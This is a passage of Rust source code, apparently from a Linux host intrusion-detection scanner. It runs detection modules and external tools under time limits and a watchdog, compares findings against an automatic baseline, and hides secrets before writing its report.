//! Running a scan: runs the selected modules and tools, compares against a baseline, applies the
//! whitelist and builds the report.

use crate::baseline::{self, Baseline};
use crate::clock;
use crate::config::Config;
use crate::external_tools::{self, Tool};
use crate::finding::{Finding, Severity};
use crate::modules::{
    auth_logs, correlate, desktop_session, fs_perms, integrity, kernel, net_proc, persistence, proc_audit, services,
    updates, Collector, ScanCtx,
};
use crate::procinfo;
use crate::report::Report;
use crate::sys::{self, SysRoot};
use std::collections::HashMap;
use std::path::PathBuf;
use std::time::{Duration, Instant};

pub mod worker;

/// The detection modules (they are defined with them, in `modules`).
pub use crate::modules::ModuleId;

#[derive(Debug, Clone)]
pub struct ScanOptions {
    pub modules: Vec<ModuleId>,
    pub tools: Vec<Tool>,
    pub deep_pid_scan: bool,
    /// How long to watch for requests to the password wallet. `None`: `wallet_watch_secs` in a full
    /// scan, otherwise not at all.
    pub watch_wallet_secs: Option<u64>,
    pub baseline_compare: Option<PathBuf>,
    /// The SHA-256 the baseline must have to be compared with ("none": there was no file). Set by
    /// the nightly run to what its watch read; a baseline that is another file by the time it is
    /// read is not used, and the run says so.
    pub baseline_sha256: Option<String>,
    /// The lowest level a person wants to see. Not applied by the scan: the summary, the verdict,
    /// the exit code and the decision about the baseline are made from everything found. A caller
    /// that shows the report cuts it with [`crate::report::Report::at_least`].
    pub min_severity: Severity,
    /// How long the modules may take (see [`TimeLimits`]).
    pub time: TimeLimits,
    /// The program that runs each module in a process of its own (the scanner itself, see
    /// [`worker`]); `None`: the modules run in this process. The default is what the
    /// program set with [`worker::enable`]; a library user that sets nothing gets `None`.
    pub module_program: Option<PathBuf>,
}

/// How long the modules of a scan may take. Each module has `module_time_limit_secs` (ten minutes)
/// and stops early when that is up; `all_modules` is the most all of them together may take, so that
/// a scan fits in the helper's 40 minutes or the nightly service's two hours with time left for the
/// steps after the modules. A module that has not ended [`GRACE`] after its limit is waited for no
/// longer: with `on_hang` the report of what was done is handed over, and the process ends.
#[derive(Debug, Clone, Default)]
pub struct TimeLimits {
    /// The most all modules together may take, counted from the start of the scan (reading the
    /// processes included); `None`: only each module's own limit.
    pub all_modules: Option<Duration>,
    /// The most the whole scan may take, the steps after the modules included; `None`: only each
    /// step's own limit (the same as a module's).
    pub whole_scan: Option<Duration>,
    /// What to do with the report when a module hangs; `None`: it is waited for (the window's own
    /// scan, which cannot end the process the window runs in).
    pub on_hang: Option<OnHang>,
    /// For tests: each module's limit instead of the whitelist's, and the time a hanging module is
    /// given after it, both unchecked. Only used on a test root (not `/`).
    pub test_times: Option<(Duration, Duration)>,
    /// For tests: modules that stall (see [`Stall`]). Only on a test root (not `/`).
    pub test_stalls: Vec<(ModuleId, Stall)>,
    /// For tests: steps before or after the modules that stall. Only on a test root.
    pub test_step_stalls: Vec<(Step, Stall)>,
    /// For tests: the memory a module's process may use instead of [`worker::MODULE_MEMORY`].
    /// Only on a test root.
    pub test_module_memory: Option<u64>,
    /// For tests: what a module's process may send back instead of [`worker::MODULE_OUTPUT`].
    /// Only on a test root.
    pub test_module_output: Option<u64>,
    /// For tests: a text that makes the hiding of secrets crash in every text that holds it. Only
    /// on a test root.
    pub test_redaction_crash: Option<String>,
}

/// The steps of a scan besides the modules, each with a time limit of its own (a module's) and
/// given up by the watchdog as a module is.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Step {
    /// Reading the processes, before the modules.
    Processes,
    /// The comparison with the baseline.
    Comparison,
    /// The linking of findings.
    Linking,
    /// The context of findings.
    Context,
    /// Hiding secrets, applying the whitelist and writing the report.
    Report,
}

impl Step {
    pub fn name(self) -> &'static str {
        match self {
            Step::Processes => "the reading of the processes",
            Step::Comparison => "the comparison with the baseline",
            Step::Linking => "the linking of findings",
            Step::Context => "the context of findings",
            Step::Report => "the writing of the report",
        }
    }
}

/// How long a module that is past its limit is waited for before the scan is ended without it.
pub const GRACE: Duration = Duration::from_secs(60);

/// The most all modules of the nightly scan may take: its service has two hours
/// (`TimeoutStartSec=2h`), and the steps after the modules and saving the report need the rest.
pub const NIGHTLY_MODULE_TIME: Duration = Duration::from_secs(100 * 60);

/// The most the whole nightly scan may take, the steps after the modules included: a step that
/// hangs is given up [`GRACE`] later, still within the service's two hours.
pub const NIGHTLY_SCAN_TIME: Duration = Duration::from_secs(110 * 60);

/// What a scan does when a module hangs: `write` gets the report of what was done (saved before
/// anything else happens), then the process ends, unless `end_process` is false (tests).
#[derive(Clone)]
pub struct OnHang {
    pub write: std::sync::Arc<dyn Fn(Report) + Send + Sync>,
    pub end_process: bool,
}

impl std::fmt::Debug for OnHang {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "OnHang {{ end_process: {} }}", self.end_process)
    }
}

/// A made-up module that stands in for a real one in tests.
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum Stall {
    /// Analyzes the same line again and again, as a loop over lines does, until it is told to stop.
    Lines,
    /// Never ends, whatever it is told: a thread waiting for a disk that does not answer.
    Never,
    /// Ends its process at once, as a crash does. Only in a module's own process (in the scanner's
    /// own process it stops with an internal error instead).
    Abort,
    /// Takes memory until there is none. Only in a module's own process, as `Abort`.
    Memory,
    /// Makes more findings than a module's process may send back in a test.
    Flood,
}

impl Default for ScanOptions {
    fn default() -> Self {
        ScanOptions {
            modules: ModuleId::ALL.to_vec(),
            tools: Vec::new(),
            deep_pid_scan: false,
            watch_wallet_secs: None,
            baseline_compare: None,
            baseline_sha256: None,
            min_severity: Severity::Info,
            time: TimeLimits::default(),
            module_program: worker::program(),
        }
    }
}

/// What a scan does with the automatic baseline (/var/lib/scanner/baseline.json).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Upkeep {
    /// Ignore it: compare only with the baseline named in the options.
    Off,
    /// Compare with it when no other baseline is named; never write it. Used by every scan except
    /// the nightly one: the window, `sudo scanner`, the helper.
    Compare,
    /// Compare with it, record verified apt upgrades in it, and save it when it is missing. **Only
    /// the nightly scan** uses this: it records what it wrote, and reports any other change to the
    /// file as `CFG-BASELINE-CHANGED`.
    Keep,
}

/// [`run_scan`], plus maintaining the automatic baseline as `upkeep` says (see [`Upkeep`] and
/// [`crate::autobaseline`]). The result is noted in the report; the SHA-256 of what the scan wrote
/// to the baseline is in `Report::baseline_written`.
pub fn run_scan_auto(
    sys: &SysRoot,
    cfg: &Config,
    opts: &ScanOptions,
    upkeep: Upkeep,
    progress: &dyn Fn(&str),
) -> Report {
    run_scan_held(sys, cfg, opts, upkeep, None, progress)
}

/// [`run_scan_auto`], with a reason (`hold`) not to write the automatic baseline in this run: the
/// nightly run's watch found the whitelist or the baseline changed since the night before, so what
/// this scan would save may be what a break-in wants taken as normal. The scan still compares, and
/// the reason is a note.
pub fn run_scan_held(
    sys: &SysRoot,
    cfg: &Config,
    opts: &ScanOptions,
    upkeep: Upkeep,
    hold: Option<&str>,
    progress: &dyn Fn(&str),
) -> Report {
    run_scan_guarded(sys, cfg, opts, upkeep, hold, None, progress)
}

/// [`run_scan_held`], and the SHA-256 of the automatic baseline as the nightly watch read it before
/// the scan (`baseline_read`, "none" for no file). When the file on disk is another one by the time
/// the run would write to it, the run writes nothing: a baseline made from the old file would take
/// back what changed it. The watch reports the change, as it does for any other.
pub fn run_scan_guarded(
    sys: &SysRoot,
    cfg: &Config,
    opts: &ScanOptions,
    upkeep: Upkeep,
    hold: Option<&str>,
    baseline_read: Option<&str>,
    progress: &dyn Fn(&str),
) -> Report {
    let mut opts = opts.clone();
    let mut held_note: Option<String> = None;
    let live = sys.is_live();
    let auto = upkeep != Upkeep::Off;
    let mut keep = upkeep == Upkeep::Keep;
    if let Some(why) = hold.filter(|_| keep) {
        // compared, but nothing is written to the baseline in this run
        keep = false;
        held_note = Some(why.to_string());
    }
    if auto && live && opts.baseline_compare.is_none() {
        opts.baseline_compare = crate::autobaseline::default_if_exists();
    }
    // as root, never compare against a baseline others can change; the command line and the window
    // refuse such a file earlier, but this holds for every caller
    let refused = opts.baseline_compare.as_deref().and_then(baseline::distrust);
    if refused.is_some() {
        opts.baseline_compare = None;
    }
    // the automatic baseline is compared with only if it is the file the watch read
    if opts.baseline_compare == Some(crate::autobaseline::default_path()) {
        opts.baseline_sha256 = baseline_read.map(str::to_string);
    }
    let mut report = run_scan(sys, cfg, &opts, progress);
    report.notes.extend(refused);
    report.notes.extend(held_note);
    if let Some(why) = no_baseline_after_failed_steps(&report).filter(|_| keep) {
        keep = false;
        report.notes.push(why);
    }
    if let (true, Some(read)) = (keep, baseline_read) {
        let now = crate::watch::digest(&crate::autobaseline::default_path());
        if now != read {
            keep = false;
            report.notes.push("The automatic baseline was not saved or updated in this run: the file changed after the nightly watch read it (CFG-BASELINE-CHANGED). Look at that finding first.".to_string());
        }
    }
    // record verified upgrades in the automatic baseline, so it follows the system
    if keep
        && live
        && report.running_as_root
        && report.baseline_compared.is_some()
        && opts.baseline_compare == Some(crate::autobaseline::default_path())
    {
        match crate::autobaseline::refresh_upgraded_written(&report, &crate::autobaseline::default_path()) {
            Ok(refresh) => {
                if refresh.updated > 0 {
                    report.notes.push(format!(
                        "The automatic baseline was updated with {} verified upgrade(s) of files and packages.",
                        refresh.updated
                    ));
                }
                if let Some(why) = refresh.held_back {
                    report.notes.push(format!(
                        "The automatic baseline was not updated with this scan's verified upgrades: {why}. They stay verified, and are taken in by the first nightly scan after that has been put right. If the change is yours, check it, then save a new baseline as root (sudo scanner --cli --baseline-save /var/lib/scanner/baseline.json)."
                    ));
                }
                report.baseline_written = refresh.written.or(report.baseline_written.take());
            }
            Err(e) => report.notes.push(format!("The baseline could not be updated with the upgrades: {e}")),
        }
    }
    if keep && live {
        let (outcome, written) = crate::autobaseline::auto_save_written(&report, &crate::autobaseline::default_path());
        if written.is_some() {
            report.baseline_written = written;
        }
        match outcome {
            crate::autobaseline::AutoBaseline::Saved(p) => {
                report.notes.push(format!(
                    "A baseline of this machine was saved automatically: {}. Later scans compare against it.",
                    p.display()
                ));
                report.baseline_auto_saved = Some(p.display().to_string());
            }
            crate::autobaseline::AutoBaseline::Completed(p, parts) => {
                report.notes.push(format!("The baseline {} was missing {}; it was added from this clean scan, so everything is compared from now on.", p.display(), parts.join(", ")));
            }
            crate::autobaseline::AutoBaseline::Skipped(why) => report.notes.push(why),
            crate::autobaseline::AutoBaseline::NotNeeded => {}
        }
    }
    report
}

/// What the progress line says about a module that is known to be slow, so the window does not look stuck.
fn slow_note(ctx: &ScanCtx, opts: &ScanOptions, m: ModuleId) -> String {
    let (sys, cfg, privileged, wallet_watch_secs) = (ctx.sys, ctx.cfg, ctx.privileged, ctx.wallet_watch_secs);
    if m == ModuleId::Integrity && opts.deep_pid_scan && privileged && sys.is_live() && cfg.journal_verify_secs > 0 {
        format!(" (verifying the system journal, at most {} s)", cfg.journal_verify_secs)
    } else if m == ModuleId::ProcAudit && wallet_watch_secs > 0 && sys.is_live() {
        format!(" (listening {wallet_watch_secs} s for programs asking the password wallet)")
    } else {
        String::new()
    }
}

/// What the modules and the external tools did.
struct Ran {
    modules_run: Vec<String>,
    module_status: Vec<crate::report::ModuleStatus>,
    tools_run: Vec<String>,
    reads: crate::reading::Reported,
}

/// The modules in order, with the external tools beside them; their findings are put after the modules'.
fn run_modules_and_tools(
    ctx: &ScanCtx,
    opts: &ScanOptions,
    times: &Times,
    col: &mut Collector,
    watch: Option<&Watch>,
    progress: &dyn Fn(&str),
) -> Ran {
    let (sys, cfg) = (ctx.sys, ctx.cfg);
    let mut modules_run = Vec::new();
    let mut module_status = Vec::new();
    let mut reads = crate::reading::Reported::default();
    // The external tools (debsums, Lynis) wait for programs that take minutes and use no more of
    // this scan than the files they read, so they run beside the modules, in a thread of their own
    // with a collector of their own, and what they found is put after the modules' findings, as
    // before. The notes that a thread keeps for itself (`cutshort`, the changeable programs) are
    // taken in that thread and handed over. Measured on a scan as administrator with debsums: the
    // tool took about as long as all the modules together.
    let inherited = worker::Inherited::of_this_thread();
    let (tools_run, tool_col, tool_handover) = std::thread::scope(|scope| {
        let tools = scope.spawn(move || {
            inherited.apply();
            worker::Handover::forget();
            let mut tool_col = Collector::default();
            let run = run_tools(sys, cfg, opts, &mut tool_col, &|_| {});
            (run, tool_col, worker::Handover::take())
        });
        if !opts.tools.is_empty() && sys.is_live() {
            progress("Running the external tools beside the modules …");
        }
        for m in ModuleId::ALL {
            if !opts.modules.contains(&m) {
                continue;
            }
            let now = Instant::now();
            if times.all_end.is_some_and(|end| now >= end) {
                module_status.push(not_checked(
                    m,
                    &format!(
                        "there was no time left for it within the {} that all modules may take together",
                        minutes(times.all_modules)
                    ),
                ));
                continue;
            }
            let until = times.until(now);
            if let Some(watch) = watch {
                // a module in a process of its own is stopped at the end of its grace; the watchdog
                // is there for a scan that cannot go on even so
                let apart = if opts.module_program.is_some() { WATCH_AFTER_STOP } else { Duration::ZERO };
                watch.started(m, until + times.grace + apart);
            }
            let slow = slow_note(ctx, opts, m);
            progress(&format!("Running {} – {}{slow} …", m.id(), m.label()));
            let (mut status, cut) = run_module_apart(m, ctx, opts, times, col, &mut reads, until);
            if cut && status.outcome != "failed" && status.outcome != NOT_CHECKED {
                status.outcome = STOPPED.into();
                let why = format!(
                    "stopped at its time limit of {}: what it had not looked at by then is not in this report",
                    minutes(until.saturating_duration_since(now))
                );
                col.note(format!("{}: {why}", m.id()));
                status.gaps.insert(0, why);
            }
            if status.outcome != "failed" && status.outcome != NOT_CHECKED {
                modules_run.push(status.module.clone());
            }
            module_status.push(status);
            if let Some(watch) = watch {
                watch.done(col, &module_status, &modules_run);
            }
        }

        tools.join().unwrap_or_else(|_| {
            let mut broken = Collector::default();
            broken.gap(
                "the external tools stopped with an internal error, so what they check is missing from this report",
            );
            (Vec::new(), broken, worker::Handover::default())
        })
    });
    col.findings.extend(tool_col.findings);
    col.notes.extend(tool_col.notes);
    col.gaps.extend(tool_col.gaps);
    tool_handover.give();
    // programs that were not run because someone other than root can change them
    for (path, why) in external_tools::take_changeable() {
        col.push(changeable_finding(&path, &why));
    }
    Ran { modules_run, module_status, tools_run, reads }
}

/// How much later than a module in a process of its own is stopped the watchdog takes over.
const WATCH_AFTER_STOP: Duration = Duration::from_secs(30);

/// Run module `m` in a process of its own when the options name the program for it (see
/// [`worker`]), or else in this process. Returns its status and whether it ended at its time
/// limit `until`. A module whose process brings nothing back is missing from the report, which says
/// so; the others are not touched.
fn run_module_apart(
    m: ModuleId,
    ctx: &ScanCtx,
    opts: &ScanOptions,
    times: &Times,
    col: &mut Collector,
    reads: &mut crate::reading::Reported,
    until: Instant,
) -> (crate::report::ModuleStatus, bool) {
    use worker::Lost;
    let stall = stall_of(ctx, opts, m);
    if let Some(program) = &opts.module_program {
        let test = !ctx.sys.is_live();
        let limits = worker::Limits {
            memory: opts.time.test_module_memory.filter(|_| test).unwrap_or(worker::MODULE_MEMORY),
            output: opts.time.test_module_output.filter(|_| test).unwrap_or(worker::MODULE_OUTPUT),
        };
        let began = Instant::now();
        match worker::run_module(program, m, ctx, col, reads, stall, until, until + times.grace, limits) {
            Ok(done) => return done,
            Err(Lost::NotStarted(why)) => col.note(format!(
                "{}: its own process could not be started ({why}), so it ran in the scanner's process",
                m.id()
            )),
            Err(Lost::Failed(why)) => return (lost(m, col, "failed", &why, began), false),
            Err(Lost::Unended(why)) => return (lost(m, col, NOT_CHECKED, &why, began), false),
        }
    }
    crate::deadline::set(Some(until));
    // a collector of its own, as in a process of its own: no module can read what another one
    // collected (that is the linking step's, after all modules), whichever way the modules run
    let mut own = Collector::default();
    let status = run_module(m, ctx, &mut own, reads, stall);
    worker::merge_collector(col, own);
    let cut = crate::deadline::reached() || Instant::now() >= until;
    crate::deadline::set(None);
    (status, cut)
}

/// The status of a module whose process brought nothing back, and the note that says so.
fn lost(m: ModuleId, col: &mut Collector, outcome: &str, why: &str, began: Instant) -> crate::report::ModuleStatus {
    col.note(format!(
        "{}: {why}. The scan is incomplete: the checks of {} are missing from this report.",
        m.id(),
        m.id()
    ));
    crate::report::ModuleStatus {
        module: m.id().to_string(),
        outcome: outcome.to_string(),
        gaps: vec![why.to_string()],
        not_in_baseline: Vec::new(),
        duration_ms: began.elapsed().as_millis(),
    }
}

/// The steps after the modules: the comparison with the baseline, the linking of findings and their
/// context. Returns the comparison and the steps that went wrong.
fn steps_after_modules(
    ctx: &ScanCtx,
    opts: &ScanOptions,
    steps: &Steps,
    col: &mut Collector,
    modules_run: &[String],
    module_status: &[crate::report::ModuleStatus],
    progress: &dyn Fn(&str),
) -> (Compared, Vec<String>) {
    let partial: Vec<String> =
        module_status.iter().filter(|s| s.outcome == STOPPED).map(|s| s.module.clone()).collect();
    let (sys, cfg) = (ctx.sys, ctx.cfg);
    // the steps after the modules each run on their own: one that goes wrong inside loses only its own
    // work, and the findings of the modules are in the report
    // and each within its time: one that is stopped at its limit is a failed step too
    let mut failed_steps: Vec<String> = Vec::new();
    let mut compared = None;
    let timed = |step: Step, col: &mut Collector, failed: &mut Vec<String>, work: &mut dyn FnMut(&mut Collector)| {
        steps.give_way();
        let ((), cut) = steps.run(step, cfg, || guarded_step(step.name(), col, failed, |col| work(col)));
        if cut {
            failed.push(stopped_step(step));
            col.gap(format!(
                "scan: NOT CHECKED \u{2013} {} was stopped at its time limit; what it had not done by then is missing",
                step.name()
            ));
        }
    };
    timed(Step::Comparison, col, &mut failed_steps, &mut |col| {
        compared = Some(compare_baseline(sys, cfg, opts, modules_run, &partial, col, progress));
    });
    let compared = compared.unwrap_or_default();
    let baseline_made = compared.baseline_made;

    progress("Linking the findings …");
    timed(Step::Linking, col, &mut failed_steps, &mut |col| {
        correlate::raise_unpackaged_starts(ctx, col);
        correlate::raise_online_odd_places(col);
        if let Some(made) = baseline_made {
            correlate::raise_new_reboot_jobs(ctx, col, made);
        }
        crate::modules::long_text::with_system(sys, || correlate::link(ctx, col));
        // files that only a package's file list claims, as noticed by any of the checks above
        crate::pkgverify::report_false_listings(sys, &mut col.findings);
    });

    progress("Adding context to the findings …");
    timed(Step::Context, col, &mut failed_steps, &mut |col| crate::context::add(sys, ctx.processes, col));
    (compared, failed_steps)
}

/// The failed step when hiding the secrets of a text failed inside (see [`hide_secrets`]).
pub const HIDING_FAILED: &str = "the hiding of secrets";

/// Pass everything that carries text from the system through [`crate::redact`]. A text whose
/// hiding fails inside is replaced by [`crate::redact::UNCHECKED`] and the rest goes on; true when
/// that happened. `crash_on`: for tests (see [`TimeLimits::test_redaction_crash`]).
fn hide_secrets(
    col: &mut Collector,
    modules: &mut [crate::report::ModuleStatus],
    spaced: &crate::redact::Known,
    crash_on: Option<&str>,
) -> bool {
    let failed = std::cell::Cell::new(false);
    let hide = |text: &mut String| {
        if crate::redact::hide_guarded(text, spaced, crash_on) {
            failed.set(true);
        }
    };
    for f in &mut col.findings {
        f.hide_secrets_with(&hide);
    }
    col.notes.iter_mut().chain(&mut col.gaps).for_each(hide);
    for module in modules {
        module.gaps.iter_mut().chain(&mut module.not_in_baseline).for_each(hide);
    }
    // what linked findings are matched by is hidden the same way, or it would no longer match
    for link in &mut col.linked {
        hide(&mut link.title);
        link.entries.iter_mut().for_each(hide);
    }
    // what the report records about connections and units
    for c in &mut col.inventory.connections {
        c.cmdline.iter_mut().for_each(hide);
    }
    for unit in &mut col.inventory.units {
        unit.exec.iter_mut().for_each(hide);
    }
    failed.get()
}

/// What the tools and the post-module checks (the baseline's package checks) left out.
fn left_out_notes(ctx: &ScanCtx, col: &mut Collector, reads: &mut crate::reading::Reported) {
    let (sys, cfg) = (ctx.sys, ctx.cfg);
    for note in sys.take_cut_short().into_iter().chain(crate::cutshort::take_cut_short()) {
        col.note(note);
    }
    for (what, limit) in sys.take_cut_user_places() {
        col.push(crate::modules::common::cut_place_finding("integrity", &what, limit));
    }
    reads.report(ModuleId::Integrity.id(), sys.take_read_log(), col, sys, cfg);

    // every finding within the level its rule is registered for (docs/CHECKS.md): a test fails on
    // one that is not; a scan notes it, and turning its rule off does not hide it
    let beyond = crate::rules::beyond(&col.findings);
    debug_assert!(beyond.is_empty(), "findings above their rule's registered level: {beyond:?}");
    if !beyond.is_empty() {
        col.note(format!(
            "{} finding(s) are more severe than their rule is registered for, so turning the rule off does not hide them: {}",
            beyond.len(),
            crate::modules::common::clip(&beyond.join("; "), 900)
        ));
    }
}

/// In tests (debug builds), every verify command of every finding must split, in a shell, into
/// exactly the words it was built from: a name from the system is one word.
#[cfg(debug_assertions)]
fn check_verify_commands(report: &Report) {
    for finding in &report.findings {
        for line in &finding.verify {
            if let Some(meant) = line.intended_words() {
                assert_eq!(
                    crate::verify::words(line).as_deref(),
                    Some(meant),
                    "{}: the command {line:?} does not read as built",
                    finding.rule
                );
            }
        }
    }
}

/// Run a full scan. Never panics because of system data; everything that could not be read ends
/// up in `Report::notes`.
pub fn run_scan(sys: &SysRoot, cfg: &Config, opts: &ScanOptions, progress: &dyn Fn(&str)) -> Report {
    let start = Instant::now();
    // dpkg's records are read once for this scan, not again from an earlier one
    sys.reset_dpkg_index();
    // what hidden values are told apart by (see `redact`)
    let key = sys.read_string("/etc/machine-id").ok().map(String::into_bytes);
    crate::redact::set_key(key.clone());
    let running_as_root = sys::is_root();
    let privileged = !sys.is_live() || running_as_root;
    let (hostname, kernel, os) = sys::host_facts(sys);
    let [hostname, kernel, os] = [hostname, kernel, os].map(|fact| crate::display::line(&fact));
    let mut col = Collector::default();
    // entries of the whitelist that match nothing, and numbers out of range: a typo is no exception
    for problem in cfg.problems() {
        col.note(format!("whitelist: {problem}"));
    }
    if !privileged {
        col.note("The scanner is not running as root: other users' processes, /var/spool/cron, /root and some /proc files cannot be read. Run with sudo for a complete scan.");
    }

    // the watchdog watches from here on: the reading of the processes, the modules and the steps
    // after them (see `TimeLimits::on_hang`)
    let times = Times::of(sys, cfg, opts, start);
    let mut header = Header {
        start,
        hostname,
        kernel,
        os,
        running_as_root,
        scan_root: sys.root().display().to_string(),
        deep_pid_scan: opts.deep_pid_scan,
        processes_read_at: None,
        spaced: crate::redact::Known::default(),
        key,
        redaction_crash: opts.time.test_redaction_crash.clone().filter(|_| !sys.is_live()),
    };
    let asked: Vec<ModuleId> = ModuleId::ALL.iter().copied().filter(|m| opts.modules.contains(m)).collect();
    let watch = opts.time.on_hang.clone().map(|on_hang| Watch::start(header.clone(), cfg.clone(), asked, on_hang));
    let steps = Steps {
        times: times.clone(),
        watch: watch.as_ref(),
        stalls: if sys.is_live() { Vec::new() } else { opts.time.test_step_stalls.clone() },
    };
    let mut failed_before: Vec<String> = Vec::new();

    let need_procs =
        [ModuleId::NetProc, ModuleId::ProcAudit, ModuleId::Services, ModuleId::Kernel, ModuleId::DesktopSession]
            .iter()
            .any(|m| opts.modules.contains(m));
    let processes_read_at = need_procs.then(|| clock::local(clock::now(), clock::STAMP));
    let processes_read = Instant::now();
    let (processes, cut) = steps.run(Step::Processes, cfg, || {
        if need_procs {
            progress("Reading processes in /proc …");
            procinfo::snapshot(sys)
        } else {
            Vec::new()
        }
    });
    if cut && need_procs {
        failed_before.push(stopped_step(Step::Processes));
        col.gap(format!(
            "scan: NOT CHECKED \u{2013} {} was stopped at its time limit after {} processes; the others are not in the process and network checks",
            Step::Processes.name(),
            processes.len()
        ));
    }
    steps.give_way();
    let wallet_watch_secs =
        opts.watch_wallet_secs.unwrap_or(if opts.deep_pid_scan { cfg.wallet_watch_secs } else { 0 }).min(600);
    let ctx = ScanCtx {
        sys,
        cfg,
        deep_pid_scan: opts.deep_pid_scan,
        wallet_watch_secs,
        privileged,
        processes: &processes,
        accounts: procinfo::read_accounts(sys),
    };

    // left over from an earlier scan in this thread
    sys.take_false_listings();
    sys.forget_scan_notes();
    // (what the external tools note from their own thread: see `cutshort`)
    crate::cutshort::take_cut_short();
    external_tools::forget_changeable();
    header.processes_read_at = processes_read_at.clone();
    header.spaced = crate::redact::Known::of_secrets(processes.iter().map(|p| p.spaced_secrets()));
    if let Some(watch) = &watch {
        watch.header(&header);
    }
    let Ran { modules_run, module_status, tools_run, mut reads } =
        run_modules_and_tools(&ctx, opts, &times, &mut col, watch.as_ref(), progress);
    let (compared, failed_after) =
        steps_after_modules(&ctx, opts, &steps, &mut col, &modules_run, &module_status, progress);
    let failed_steps: Vec<String> = failed_before.into_iter().chain(failed_after).collect();
    left_out_notes(&ctx, &mut col, &mut reads);

    // the processes were read at the start; a long scan (the file walk, the journal) ends much later
    let processes_age_secs =
        (need_procs && processes_read.elapsed() >= STALE_PROCESSES).then(|| processes_read.elapsed().as_secs());
    if let (Some(age), Some(at)) = (processes_age_secs, &processes_read_at) {
        col.note(stale_processes_note(at, age));
    }
    steps.give_way();
    let (report, _) = steps.run(Step::Report, cfg, || {
        finish(cfg, &header, col, module_status, modules_run, tools_run, compared, failed_steps, processes_age_secs)
    });
    // the watchdog took over at the very end: it writes the report, not this thread
    if watch.as_ref().is_some_and(|w| !w.finish()) {
        loop {
            std::thread::sleep(Duration::from_secs(60));
        }
    }
    #[cfg(debug_assertions)]
    check_verify_commands(&report);
    crate::redact::set_key(None);
    progress("Done.");
    report
}

/// The note for processes that were read long before the scan ended.
fn stale_processes_note(read_at: &str, age_secs: u64) -> String {
    format!(
        "The processes were read at {read_at}, {} min {} s before this scan ended: programs that started or ended since are not in the process and network checks. Scan again for a current picture.",
        age_secs / 60,
        age_secs % 60
    )
}

/// How long after the processes were read a scan says they are out of date.
const STALE_PROCESSES: std::time::Duration = std::time::Duration::from_secs(60);

/// What a module's read log says was not looked at, in a few words each.
/// What reading left out, as gaps of the module: (all of them, those that keep no baseline from
/// being saved). A FUSE file system is not read however often the scan runs, and nothing in it is
/// saved as known or reported as gone (see `baseline::compare_with`), so it keeps no baseline back.
fn gaps_of(log: &crate::sys::ReadLog) -> (Vec<String>, Vec<String>) {
    let count = |n: usize, one: &str, many: &str| match n {
        0 => None,
        1 => Some(format!("1 {one}")),
        n => Some(format!("{n} {many}")),
    };
    let fuse: Vec<String> = [
        count(log.fuse.len(), "FUSE file system left alone", "FUSE file systems left alone"),
        count(
            log.root_fuse.len(),
            "FUSE file system mounted by root whose files were not opened",
            "FUSE file systems mounted by root whose files were not opened",
        ),
    ]
    .into_iter()
    .flatten()
    .collect();
    // a file the module also could not compare with its package is said once, there
    let unreadable = log.unreadable.keys().filter(|path| !log.unread.contains(*path)).count() + log.unreadable_more;
    let mut all: Vec<String> = [
        count(log.cut.len(), "file read only in part", "files read only in part"),
        count(
            log.refused.len(),
            "file not read for a user who may not read it",
            "files not read for users who may not read them",
        ),
        count(unreadable, "file that could not be read", "files that could not be read"),
        count(
            log.tables.len(),
            "mount table not read in full (FUSE file systems were not entered where it could not tell)",
            "mount tables not read in full (FUSE file systems were not entered where they could not tell)",
        ),
        count(
            log.unsteady.len(),
            "file that kept changing while it was hashed",
            "files that kept changing while they were hashed",
        ),
        count(log.odd_names.len(), "name that is not text left out", "names that are not text left out"),
        count(log.deep_dirs.len(), "folder too deep to be searched in full", "folders too deep to be searched in full"),
        count(
            log.big_dirs.len(),
            "folder with too many names searched only in part",
            "folders with too many names searched only in part",
        ),
    ]
    .into_iter()
    .flatten()
    .collect();
    all.extend(fuse.iter().cloned());
    (all, fuse)
}

/// Run one module, so that an internal error in it loses only its own checks, and say how it went:
/// complete, limited (what it could not look at) or failed.
pub(crate) fn run_module(
    m: ModuleId,
    ctx: &ScanCtx,
    col: &mut Collector,
    reads: &mut crate::reading::Reported,
    stall: Option<Stall>,
) -> crate::report::ModuleStatus {
    let began = Instant::now();
    let gaps_before = col.gaps.len();
    let work = || match m {
        _ if stall == Some(Stall::Flood) => flood(col),
        _ if stall.is_some() => stall_for_a_test(ctx.cfg, stall),
        ModuleId::NetProc => net_proc::run(ctx, col),
        ModuleId::ProcAudit => proc_audit::run(ctx, col),
        ModuleId::FsPerms => fs_perms::run(ctx, col),
        ModuleId::Persistence => persistence::run(ctx, col),
        ModuleId::DesktopSession => desktop_session::run(ctx, col),
        ModuleId::Updates => updates::run(ctx, col),
        ModuleId::AuthLogs => auth_logs::run(ctx, col),
        ModuleId::Kernel => kernel::run(ctx, col),
        ModuleId::Services => services::run(ctx, col),
        ModuleId::Integrity => integrity::run(ctx, col),
    };
    let ran = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        crate::modules::long_text::with_system(ctx.sys, work)
    }));
    // searches that stopped at their limit, and tools that did not finish
    for note in ctx.sys.take_cut_short().into_iter().chain(crate::cutshort::take_cut_short()) {
        col.gap(format!("{}: {note}", m.id()));
    }
    for (what, limit) in ctx.sys.take_cut_user_places() {
        col.push(crate::modules::common::cut_place_finding(m.id(), &what, limit));
    }
    let log = ctx.sys.take_read_log();
    let (mut gaps, fuse_gaps) = gaps_of(&log);
    col.inventory.left_alone.extend(log.fuse.keys().chain(&log.root_fuse).cloned());
    reads.report(m.id(), log, col, ctx.sys, ctx.cfg);
    // what the module itself said it could not look at (`Collector::gap`), not guessed from text
    gaps.extend(col.gaps[gaps_before.min(col.gaps.len())..].iter().map(|n| crate::modules::common::clip(n, 200)));
    let duration_ms = began.elapsed().as_millis();
    let module = m.id().to_string();
    let not_in_baseline: Vec<String> = col
        .outside_baseline
        .iter()
        .map(|n| crate::modules::common::clip(n, 200))
        .filter(|n| gaps.contains(n))
        .chain(fuse_gaps)
        .collect();
    match ran {
        Ok(()) => {
            let outcome = if gaps.is_empty() { "complete" } else { "limited" };
            crate::report::ModuleStatus { module, outcome: outcome.into(), gaps, not_in_baseline, duration_ms }
        }
        Err(panic) => {
            let why = panic
                .downcast_ref::<&str>()
                .map(|s| s.to_string())
                .or_else(|| panic.downcast_ref::<String>().cloned())
                .unwrap_or_else(|| "an internal error".into());
